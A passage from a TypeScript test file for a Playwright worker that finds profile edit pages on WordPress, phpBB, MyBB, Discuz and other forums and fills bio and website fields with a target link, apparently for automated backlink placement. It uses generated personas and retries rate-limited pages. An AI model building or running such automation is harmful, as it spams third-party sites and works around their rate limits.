      evaluateAll: vi.fn(async () => (currentUrl === "https://site.example/submit" ? [publicUrl] : []))
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = {
      ...empty,
      count: vi.fn(async () => 1)
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async (_callback: unknown, expected: string) => currentUrl === publicUrl && expected === "https://target.example/page?x=1 2"),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return links;
        if (selector.includes("input[type='url']")) return link;
        if (selector.includes("textarea")) return description;
        if (selector.includes("input[name*='title'")) return title;
        if (selector.includes("button") || selector.includes("input[type='submit']")) return save;
        return empty;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/submit", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(page.goto).toHaveBeenCalledWith(publicUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(
      expect.arrayContaining([
        { field: "title", value: "Target ] <Anchor>" },
        { field: "description", value: "Profile description" },
        { field: "link", value: "https://target.example/page?x=1 2" }
      ])
    );
    expect(state.profileUrl).toBe(publicUrl);
    expect(state.placedUrl).toBe(publicUrl);
  });

  it("resolves public placement URLs from direct submit pages", async () => {
    let currentUrl = "https://site.example/submit";
    const publicUrl = "https://site.example/listings/target-anchor";
    const links = {
      first: () => links,
      nth: () => links,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => (currentUrl === "https://site.example/submit" ? [publicUrl] : []))
    };
    const body = {
      first: () => body,
      nth: () => body,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => true),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async (_callback: unknown, expected: string) => currentUrl === publicUrl && expected === "https://target.example/page?x=1 2"),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return links;
        return empty;
      })
    };

    const placedUrl = await resolvePublicPlacementUrlFromPage(
      page as never,
      "https://target.example/page?x=1 2",
      {},
      job,
      Date.now() + 10_000,
      "https://site.example/submit"
    );

    expect(page.goto).toHaveBeenCalledWith(publicUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(placedUrl).toBe(publicUrl);
  });

  it("uses workbook examples to prefer matching public URL formats", async () => {
    let currentUrl = "https://site.example/create-blog";
    const publicUrl = "https://site.example/read-blog/20372";
    const workbookJob = {
      ...job,
      site: {
        ...job.site,
        scenarios: [
          {
            id: "scenario-1",
            version: 1,
            status: "active",
            schema: { noLegacyTemplateWorkbookExampleUrls: ["https://site.example/read-blog/1371"] }
          }
        ]
      }
    } satisfies WorkerJobPayload;
    const links = {
      first: () => links,
      nth: () => links,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => (currentUrl === "https://site.example/create-blog" ? ["https://site.example/contact-us", publicUrl] : []))
    };
    const body = {
      first: () => body,
      nth: () => body,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => true),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async (_callback: unknown, expected: string) => currentUrl === publicUrl && expected === "https://target.example/page?x=1 2"),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return links;
        return empty;
      })
    };

    const placedUrl = await resolvePublicPlacementUrlFromPage(
      page as never,
      "https://target.example/page?x=1 2",
      {},
      workbookJob,
      Date.now() + 10_000,
      "https://site.example/create-blog"
    );

    expect(page.goto).toHaveBeenCalledWith(publicUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(page.goto).not.toHaveBeenCalledWith("https://site.example/contact-us", expect.anything());
    expect(placedUrl).toBe(publicUrl);
  });

  it("uses workbook root article examples to probe anchor slug public URLs", async () => {
    let currentUrl = "https://site.example/create-post";
    const publicUrl = "https://site.example/target-anchor";
    const workbookJob = {
      ...job,
      site: {
        ...job.site,
        scenarios: [
          {
            id: "scenario-1",
            version: 1,
            status: "active",
            schema: { noLegacyTemplateWorkbookExampleUrls: ["https://site.example/old-root-article-slug"] }
          }
        ]
      }
    } satisfies WorkerJobPayload;
    const links = {
      first: () => links,
      nth: () => links,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const body = {
      first: () => body,
      nth: () => body,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => true),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async (_callback: unknown, expected: string) => currentUrl === publicUrl && expected === "https://target.example/page?x=1 2"),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return body;
        if (selector === "a[href]") return links;
        return empty;
      })
    };

    const placedUrl = await resolvePublicPlacementUrlFromPage(
      page as never,
      "https://target.example/page?x=1 2",
      {},
      workbookJob,
      Date.now() + 10_000,
      "https://site.example/create-post"
    );

    expect(page.goto).toHaveBeenCalledWith(publicUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(placedUrl).toBe(publicUrl);
  });

  it("treats profile discovery 429 pages as retryable rate limits", async () => {
    const page = {
      url: () => "https://site.example/dashboard",
      goto: vi.fn(async () => undefined),
      waitForTimeout: vi.fn(async () => undefined),
      waitForLoadState: vi.fn(async () => undefined),
      content: vi.fn(async () => "<html><head><title>429 Too Many Requests</title></head><body>Too Many Requests</body></html>"),
      locator: vi.fn(() => {
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 0),
          isVisible: vi.fn(async () => false),
          evaluateAll: vi.fn(async () => []),
          waitFor: vi.fn(async () => undefined)
        };
        return locator;
      })
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
        job,
        {}
      )
    ).rejects.toMatchObject({
      errorType: "rate_limited",
      retryable: true,
      context: {
        manualReviewCode: "profile_rate_limited",
        currentUrl: "https://site.example/dashboard"
      }
    } satisfies Partial<PlaywrightStepError>);
  });

  it("waits briefly for JS-rendered profile fields before probing", async () => {
    let hydrated = false;
    const currentUrl = "https://site.example/settings/profile";
    const fills: Array<{ selector: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      waitForTimeout: vi.fn(async () => {
        hydrated = true;
      }),
      locator: vi.fn((selector: string) => {
        const isVisibleSelector = () => hydrated && (selector.includes("textarea") || selector.includes("input[type='url']") || selector.includes("button"));
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 1),
          isVisible: vi.fn(async () => isVisibleSelector()),
          evaluateAll: vi.fn(async () => []),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () => {
            if (selector.includes("input[type='url']")) return { tag: "input", inputType: "url", contentEditable: false };
            return { tag: "textarea", inputType: "", contentEditable: false };
          }),
          fill: vi.fn(async (value: string) => {
            fills.push({ selector, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 3_000 },
      job,
      {}
    );

    expect(page.waitForTimeout).toHaveBeenCalled();
    expect(fills).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ value: "Profile description" }),
        expect.objectContaining({ value: "https://target.example/page?x=1 2" })
      ])
    );
  });

  it("discovers broader profile fields on account edit fallback pages", async () => {
    let currentUrl = "https://site.example/profile";
    const fills: Array<{ selector: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isVisibleSelector = () => {
          const onEditPage = currentUrl === "https://site.example/account/edit";
          return onEditPage && (selector.includes("signature") || selector.includes("uri") || selector.includes("button"));
        };
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 1),
          isVisible: vi.fn(async () => isVisibleSelector()),
          evaluateAll: vi.fn(async () => ["https://site.example/account/edit"]),
          waitFor: vi.fn(async () => {
            if (isVisibleSelector()) return undefined;
            throw new Error("not visible");
          }),
          evaluate: vi.fn(async () => {
            if (selector.includes("uri")) return { tag: "input", inputType: "text", contentEditable: false };
            return { tag: "textarea", inputType: "", contentEditable: false };
          }),
          fill: vi.fn(async (value: string) => {
            fills.push({ selector, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/account/edit", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ value: "Profile description" }),
        expect.objectContaining({ value: "https://target.example/page?x=1 2" })
      ])
    );
    expect(state.profileUrl).toBe("https://site.example/account/edit");
    expect(state.placedUrl).toBe("https://site.example/account/edit");
  });

  it("follows edit links discovered after opening a profile page", async () => {
    let currentUrl = "https://site.example/dashboard";
    const fills: Array<{ selector: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isEditPage = currentUrl === "https://site.example/members/me/edit";
        const isVisibleSelector = () => isEditPage && (selector.includes("textarea") || selector.includes("uri") || selector.includes("button"));
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 1),
          isVisible: vi.fn(async () => isVisibleSelector()),
          evaluateAll: vi.fn(async () => {
            if (currentUrl === "https://site.example/dashboard") return ["https://site.example/profile"];
            if (currentUrl === "https://site.example/profile") return ["https://site.example/members/me/edit"];
            return [];
          }),
          waitFor: vi.fn(async () => {
            if (isVisibleSelector()) return undefined;
            throw new Error("not visible");
          }),
          evaluate: vi.fn(async () => {
            if (selector.includes("uri")) return { tag: "input", inputType: "text", contentEditable: false };
            return { tag: "textarea", inputType: "", contentEditable: false };
          }),
          fill: vi.fn(async (value: string) => {
            fills.push({ selector, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/profile", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(page.goto).toHaveBeenCalledWith("https://site.example/members/me/edit", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(page.goto).not.toHaveBeenCalledWith("https://site.example/profile/edit", expect.anything());
    expect(fills).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ value: "Profile description" }),
        expect.objectContaining({ value: "https://target.example/page?x=1 2" })
      ])
    );
    expect(state.profileUrl).toBe("https://site.example/members/me/edit");
    expect(state.placedUrl).toBe("https://site.example/members/me/edit");
  });

  it("derives edit URLs from forum profile subpages when no edit link is visible", async () => {
    let currentUrl = "https://site.example/forums/users/squidge/topics/";
    const fills: Array<{ selector: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isEditPage = currentUrl === "https://site.example/forums/users/squidge/edit/";
        const isVisibleSelector = () => isEditPage && (selector.includes("textarea") || selector.includes("uri") || selector.includes("button"));
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 1),
          isVisible: vi.fn(async () => isVisibleSelector()),
          evaluateAll: vi.fn(async () => []),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () => {
            if (selector.includes("uri")) return { tag: "input", inputType: "text", contentEditable: false };
            return { tag: "textarea", inputType: "", contentEditable: false };
          }),
          fill: vi.fn(async (value: string) => {
            fills.push({ selector, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/forums/users/squidge/edit/", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ value: "Profile description" }),
        expect.objectContaining({ value: "https://target.example/page?x=1 2" })
      ])
    );
    expect(state.profileUrl).toBe("https://site.example/forums/users/squidge/edit/");
    expect(state.placedUrl).toBe("https://site.example/forums/users/squidge/edit/");
  });

  it("tries Discuz profile control-panel fallback URLs", async () => {
    let currentUrl = "https://site.example/member.php?mod=register";
    const fills: Array<{ selector: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isDiscuzProfilePage = currentUrl === "https://site.example/home.php?mod=spacecp&ac=profile";
        const isVisibleSelector = () => isDiscuzProfilePage && (selector.includes("bio") || selector.includes("site") || selector.includes("button"));
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 1),
          isVisible: vi.fn(async () => isVisibleSelector()),
          evaluateAll: vi.fn(async () => []),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () => {
            if (selector.includes("site")) return { tag: "input", inputType: "text", contentEditable: false };
            return { tag: "textarea", inputType: "", contentEditable: false };
          }),
          fill: vi.fn(async (value: string) => {
            fills.push({ selector, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/home.php?mod=spacecp&ac=profile", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ value: "Profile description" }),
        expect.objectContaining({ value: "https://target.example/page?x=1 2" })
      ])
    );
    expect(state.profileUrl).toBe("https://site.example/home.php?mod=spacecp&ac=profile");
    expect(state.placedUrl).toBe("https://site.example/home.php?mod=spacecp&ac=profile");
  });

  it("tries WordPress admin profile fallback URLs", async () => {
    let currentUrl = "https://site.example/wp-login.php?action=register";
    const fills: Array<{ selector: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isWordPressProfilePage = currentUrl === "https://site.example/wp-admin/profile.php";
        const isVisibleSelector = () =>
          isWordPressProfilePage && (selector.includes("textarea") || selector.includes("website") || selector.includes("button"));
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 1),
          isVisible: vi.fn(async () => isVisibleSelector()),
          evaluateAll: vi.fn(async () => []),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () => {
            if (selector.includes("website")) return { tag: "input", inputType: "url", contentEditable: false };
            return { tag: "textarea", inputType: "", contentEditable: false };
          }),
          fill: vi.fn(async (value: string) => {
            fills.push({ selector, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/wp-admin/profile.php", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ value: "Profile description" }),
        expect.objectContaining({ value: "https://target.example/page?x=1 2" })
      ])
    );
    expect(state.profileUrl).toBe("https://site.example/wp-admin/profile.php");
    expect(state.placedUrl).toBe("https://site.example/wp-admin/profile.php");
  });

  it("tries classic forum control-panel URLs from workbook profile examples", async () => {
    let currentUrl = "https://site.example/register";
    const fills: Array<{ selector: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isPhpBbProfilePage = currentUrl === "https://site.example/forum/ucp.php?i=ucp_profile&mode=profile_info";
        const isVisibleSelector = () => isPhpBbProfilePage && (selector.includes("signature") || selector.includes("homepage") || selector.includes("button"));
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 1),
          isVisible: vi.fn(async () => isVisibleSelector()),
          evaluateAll: vi.fn(async () => []),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () => {
            if (selector.includes("homepage")) return { tag: "input", inputType: "text", contentEditable: false };
            return { tag: "textarea", inputType: "", contentEditable: false };
          }),
          fill: vi.fn(async (value: string) => {
            fills.push({ selector, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "discoverAndFillProfilePlacement",
        descriptionValue: "{{description}}",
        linkValue: "{{plainUrl}}",
        timeoutMs: 10_000,
        exampleProfileUrls: ["https://site.example/forum/memberlist.php?mode=viewprofile&u=12345"]
      },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith(
      "https://site.example/forum/ucp.php?i=ucp_profile&mode=profile_info",
      expect.objectContaining({ waitUntil: "domcontentloaded" })
    );
    expect(fills).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ value: "Profile description" }),
        expect.objectContaining({ value: "https://target.example/page?x=1 2" })
      ])
    );
    expect(state.profileUrl).toBe("https://site.example/forum/ucp.php?i=ucp_profile&mode=profile_info");
    expect(state.placedUrl).toBe("https://site.example/forum/ucp.php?i=ucp_profile&mode=profile_info");
  });

  it("tries MyBB and vBulletin user control-panel fallback URLs", async () => {
    let currentUrl = "https://site.example/member.php?action=register";
    const fills: Array<{ selector: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isMyBbProfilePage = currentUrl === "https://site.example/usercp.php?action=profile";
        const isVisibleSelector = () => isMyBbProfilePage && (selector.includes("signature") || selector.includes("website") || selector.includes("button"));
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 1),
          isVisible: vi.fn(async () => isVisibleSelector()),
          evaluateAll: vi.fn(async () => []),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () => {
            if (selector.includes("website")) return { tag: "input", inputType: "url", contentEditable: false };
            return { tag: "textarea", inputType: "", contentEditable: false };
          }),
          fill: vi.fn(async (value: string) => {
            fills.push({ selector, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/usercp.php?action=profile", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ value: "Profile description" }),
        expect.objectContaining({ value: "https://target.example/page?x=1 2" })
      ])
    );
    expect(state.profileUrl).toBe("https://site.example/usercp.php?action=profile");
    expect(state.placedUrl).toBe("https://site.example/usercp.php?action=profile");
  });

  it("fills label-only custom profile fields with DOM heuristics", async () => {
    let currentUrl = "https://site.example/forums/register/";
    const domFills: Array<{ descriptionValue: string; plainUrl: string; linkHtml: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      evaluate: vi.fn(async (_callback: unknown, input: string | { descriptionValue: string; plainUrl: string; linkHtml: string }) => {
        if (typeof input === "string") return false;
        if (currentUrl !== "https://site.example/forums/account/account-details") return { descriptionFilled: false, linkFilled: false };
        domFills.push(input);
        return { descriptionFilled: true, linkFilled: true };
      }),
      locator: vi.fn(() => {
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 0),
          isVisible: vi.fn(async () => false),
          evaluateAll: vi.fn(async () => []),
          waitFor: vi.fn(async () => undefined),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/forums/account/account-details", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(domFills).toEqual([
      expect.objectContaining({
        descriptionValue: "Profile description",
        plainUrl: "https://target.example/page?x=1 2"
      })
    ]);
    expect(state.profileUrl).toBe("https://site.example/forums/account/account-details");
    expect(state.placedUrl).toBe("https://site.example/forums/account/account-details");
  });

  it("prioritizes generated account profile URLs over public forum profiles", async () => {
    let currentUrl = "https://site.example/dashboard";
    const fills: Array<{ selector: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isOwnedEditPage = currentUrl === "https://site.example/forums/users/mayabennettjob1/edit/";
        const isVisibleSelector = () =>
          isOwnedEditPage && (selector.includes("textarea") || selector.includes("input[type='url']") || selector.includes("button"));
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 1),
          isVisible: vi.fn(async () => isVisibleSelector()),
          evaluateAll: vi.fn(async () => ["https://site.example/forums/users/public-user/"]),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () => {
            if (selector.includes("input[type='url']")) return { tag: "input", inputType: "url", contentEditable: false };
            return { tag: "textarea", inputType: "", contentEditable: false };
          }),
          fill: vi.fn(async (value: string) => {
            fills.push({ selector, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = { profileName: "Maya Bennett", profileSlug: "maya-bennett" };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "discoverAndFillProfilePlacement",
        descriptionValue: "{{description}}",
        linkValue: "{{plainUrl}}",
        timeoutMs: 10_000
      },
      job,
      state
    );

    expect(page.goto).toHaveBeenNthCalledWith(
      1,
      "https://site.example/forums/users/mayabennettjob1/edit/",
      expect.objectContaining({ waitUntil: "domcontentloaded" })
    );
    expect(page.goto).not.toHaveBeenCalledWith("https://site.example/forums/users/public-user/edit/", expect.anything());
    expect(fills).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ value: "Profile description" }),
        expect.objectContaining({ value: "https://target.example/page?x=1 2" })
      ])
    );
    expect(state.profileUrl).toBe("https://site.example/forums/users/mayabennettjob1/edit/");
    expect(state.placedUrl).toBe("https://site.example/forums/users/mayabennettjob1/edit/");
  });

  it("does not prefix owned forum profile URLs with nested account paths", async () => {
    let currentUrl = "https://site.example/forums/my/preferences/account";
    const fills: Array<{ selector: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isOwnedEditPage = currentUrl === "https://site.example/forums/users/mayabennettjob1/edit/";
        const isVisibleSelector = () =>
          isOwnedEditPage && (selector.includes("textarea") || selector.includes("input[type='url']") || selector.includes("button"));
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 1),
          isVisible: vi.fn(async () => isVisibleSelector()),
          evaluateAll: vi.fn(async () => []),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () => {
            if (selector.includes("input[type='url']")) return { tag: "input", inputType: "url", contentEditable: false };
            return { tag: "textarea", inputType: "", contentEditable: false };
          }),
          fill: vi.fn(async (value: string) => {
            fills.push({ selector, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = { profileName: "Maya Bennett", profileSlug: "maya-bennett" };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "discoverAndFillProfilePlacement",
        descriptionValue: "{{description}}",
        linkValue: "{{plainUrl}}",
        timeoutMs: 10_000
      },
      job,
      state
    );

    const gotoUrls = page.goto.mock.calls.map(([url]) => url);
    expect(gotoUrls).toContain("https://site.example/forums/users/mayabennettjob1/edit/");
    expect(gotoUrls).not.toContain("https://site.example/forums/my/preferences/forums/users/mayabennettjob1/edit/");
    expect(gotoUrls).not.toContain("https://site.example/forums/forums/users/mayabennettjob1/edit/");
    expect(fills).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ value: "Profile description" }),
        expect.objectContaining({ value: "https://target.example/page?x=1 2" })
      ])
    );
  });

  it("skips readonly profile link fields during runtime discovery", async () => {
    const fills: Array<{ field: string; value: string }> = [];
    const makeFillableProbe = (fillable: boolean, mode: { tag: string; inputType: string; contentEditable: boolean }) => {
      let evaluateCalls = 0;
      return vi.fn(async () => {
        evaluateCalls += 1;
        return evaluateCalls === 1 ? fillable : mode;
      });
    };
    const description = {
      first: () => description,
      nth: () => description,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => true),
      waitFor: vi.fn(async () => undefined),
      evaluate: makeFillableProbe(true, { tag: "textarea", inputType: "", contentEditable: false }),
      fill: vi.fn(async (value: string) => {
        fills.push({ field: "description", value });
      }),
      click: vi.fn(async () => undefined)
    };
    const readonlyLink = {
      first: () => readonlyLink,
      nth: () => readonlyLink,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => true),
      waitFor: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => false),
      fill: vi.fn()
    };
    const editableLink = {
      first: () => editableLink,
      nth: () => editableLink,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => true),
      waitFor: vi.fn(async () => undefined),
      evaluate: makeFillableProbe(true, { tag: "input", inputType: "url", contentEditable: false }),
      fill: vi.fn(async (value: string) => {
        fills.push({ field: "link", value });
      })
    };
    const linkCollection = {
      count: vi.fn(async () => 2),
      nth: vi.fn((index: number) => (index === 0 ? readonlyLink : editableLink))
    };
    const save = {
      first: () => save,
      nth: () => save,
      count: vi.fn(async () => 1),
      isVisible: vi.fn(async () => true),
      waitFor: vi.fn(async () => undefined),
      click: vi.fn(async () => undefined)
    };
    const empty = {
      first: () => empty,
      nth: () => empty,
      count: vi.fn(async () => 0),
      isVisible: vi.fn(async () => false),
      waitFor: vi.fn(async () => undefined),
      evaluateAll: vi.fn(async () => [])
    };
    const page = {
      url: () => "https://site.example/settings/profile",
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        if (selector === "body") return empty;
        if (selector.includes("textarea")) return description;
        if (selector.includes("input[type='url']")) return linkCollection;
        if (selector.includes("button") || selector.includes("input[type='submit']")) return save;
        return empty;
      })
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      {}
    );

    expect(readonlyLink.fill).not.toHaveBeenCalled();
